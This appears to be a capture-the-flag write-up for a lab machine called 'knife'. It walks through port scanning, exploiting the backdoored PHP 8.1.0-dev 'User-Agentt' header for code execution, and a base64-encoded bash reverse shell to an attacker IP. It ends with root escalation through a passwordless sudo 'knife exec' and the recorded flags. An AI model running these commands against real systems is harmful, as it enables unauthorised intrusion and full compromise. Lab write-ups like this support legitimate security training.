## Testing

Start: 2026-12-11 09:45

IP:
```IP
10.129.94.85
```
---
ports

```
sudo nmap -p- -Pn -n -vv --min-rate=5000 10.129.94.85 -oA network/nmap_ports
```

![](screenshots/01.png)

SSH, HTTP

service

```
sudo nmap -p22,80 -Pn -n -vv --min-rate=5000 -sCV 10.129.94.85 -oA network/nmap_service
```

![](screenshots/02.png)

- SSH: OpenSSH 8.2p1 Ubuntu
- HTTP: Apache 2.4.41

HTTP 80

Browsing: http://10.129.94.85/

![](screenshots/03.png)

Tech

![](screenshots/04.png)

PHP 8.1.0

Fuzzing

Endpoints

```
ffuf -u http://10.129.94.85/FUZZ -w /opt/wordlists/SecLists/Discovery/Web-Content/raft-medium-directories.txt
```

`server-status`

Searching for PHP version find RCE vulnerability: https://www.exploit-db.com/exploits/49933. PHP 8.1.0-dev version was released with a backdoor. An attacker can execute arbitrary code by sending the `User-Agentt` header. The  exploit uses the backdoor to provide a pseudo shell on the host.

```
python3 exploit.py
```

![](screenshots/05.png)

RCE as `james`

Rev shell

Listener

```
nc -nlvp 9001
```

Create b64

```
echo "bash -c 'bash -i >& /dev/tcp/10.10.14.43/9001 0>&1'" | base64 -w0
```
`YmFzaCAtYyAnYmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC40My85MDAxIDA+JjEnCg==`

Execute it

```
echo YmFzaCAtYyAnYmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC40My85MDAxIDA+JjEnCg== | base64 -d | bash 2>/dev/null
```

Connected. Context

```
whoami && ifconfig | grep inet
```

![](screenshots/06.png)

Connected as `james` to target system `knife` with IP: 10.129.94.85

Upgrading shell

```
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

CTRL + Z

```
stty raw -echo; fg
```

ENTER

User flag

```
cat /home/james/user.txt
```

![](screenshots/07.png)

user.txt: `aac265c1495983577bf5dff156f9b58e`

Enumerating SUID bins

```
find / -perm -4000 2>/dev/null
```

No interesting SUID bin

Have no password but can enumerate sudo privileges any ways

```
sudo -l
```

![](screenshots/08.png)

Can run `/usr/bin/knife` as root without providing password

Searching on GTFObins: https://gtfobins.org/gtfobins/knife/#inherit

```
sudo /usr/bin/knife exec -E '/bin/bash'
```

Error

```
sudo /usr/bin/knife exec -E 'exec "/bin/bash"'
```

Works, shell as root. Context and proof

```
whoami && ifconfig && cat /root/root.txt
```

![](screenshots/09.png)

Shell as `root` in target system `knife` with IP: 10.129.94.85

root.txt: `e6793d51145f0d560321693a4d806414`

End: 2026-12-11 10:20

---
#### Post-testing
##### Timeframe
Start: 2026-12-11 09:45

End: 2026-12-11 10:20

Total time: 0h 35 min
##### Techniques
- Exploiting Backdoored PHP 8.1.0-dev -> RCE
- Abusing `knife` sudo privilege, execute `/bin/bash`-> Shell as root
##### Sources
- PHP 8.1.0-dev exploit: https://www.exploit-db.com/exploits/49933
- GTFObins `knife`: https://gtfobins.org/gtfobins/knife/#inherit
